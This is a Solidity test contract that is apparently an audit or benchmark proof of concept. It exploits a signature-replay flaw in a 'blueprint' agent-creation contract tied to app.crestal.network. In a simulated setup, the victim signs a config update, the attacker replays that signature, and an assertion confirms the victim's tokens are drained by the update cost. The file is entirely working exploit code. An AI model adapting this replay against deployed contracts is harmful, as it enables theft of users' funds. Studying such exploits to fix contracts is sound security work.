// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_105_L00_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    uint256 private constant ATTACKER_PK = 0xB0B;
    uint256 private constant COST = 100e18;

    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "https://server";
    string private constant UPDATED_CONFIG = "updatedConfig";
    string private constant SIGNING_DOMAIN = "app.crestal.network";

    address private victim;
    address private attacker;
    bytes32 private projId;
    bytes32 private reqId;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupProtocol();
        _setupVictim();
        _createAgent();

        bytes memory sig = _signUpdate();
        _victimUpdate(sig);

        uint256 beforeBal = mockToken.balanceOf(victim);
        _attackerReplay(sig);
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(beforeBal - afterBal, COST, "replay did not drain victim");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private {
        projId = keccak256("replay-project");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projId,
            PROPOSAL,
            workerAddress,
            SERVER_URL,
            address(mockToken)
        );
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, UPDATED_CONFIG, SIGNING_DOMAIN);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _victimUpdate(bytes memory sig) private {
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projId,
            reqId,
            UPDATED_CONFIG,
            sig
        );
    }

    function _attackerReplay(bytes memory sig) private {
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projId,
            reqId,
            UPDATED_CONFIG,
            sig
        );
    }
}
